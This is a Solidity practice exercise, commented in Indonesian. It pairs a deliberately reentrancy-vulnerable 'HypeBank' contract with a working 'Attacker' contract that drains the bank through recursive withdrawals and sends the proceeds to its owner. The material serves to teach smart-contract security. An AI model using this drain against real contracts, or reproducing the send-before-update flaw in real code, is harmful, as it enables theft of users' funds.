// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/// Kontrak latihan yang sengaja rentan. Jangan diubah dulu.
contract HypeBank {
    mapping(address => uint256) public balanceOf;

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        uint256 amount = balanceOf[msg.sender];
        require(amount > 0, "nothing to withdraw");
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "HYPE transfer failed");
        balanceOf[msg.sender] = 0;
    }
}

/// Tulis seranganmu di sini.
contract Attacker {
    HypeBank public immutable bank;
    address public immutable owner;

    constructor(HypeBank bank_) {
        bank = bank_;
        owner = msg.sender;
    }

    /// Dipanggil owner dengan modal, misalnya 1 HYPE.
    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdrawAll();

        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "loot not delivered");
    }

    /// Berjalan setiap kali bank mengirim HYPE ke sini.
    receive() external payable {
        if (address(bank).balance >= bank.balanceOf(address(this))) {
            bank.withdrawAll();
        }
    }
}
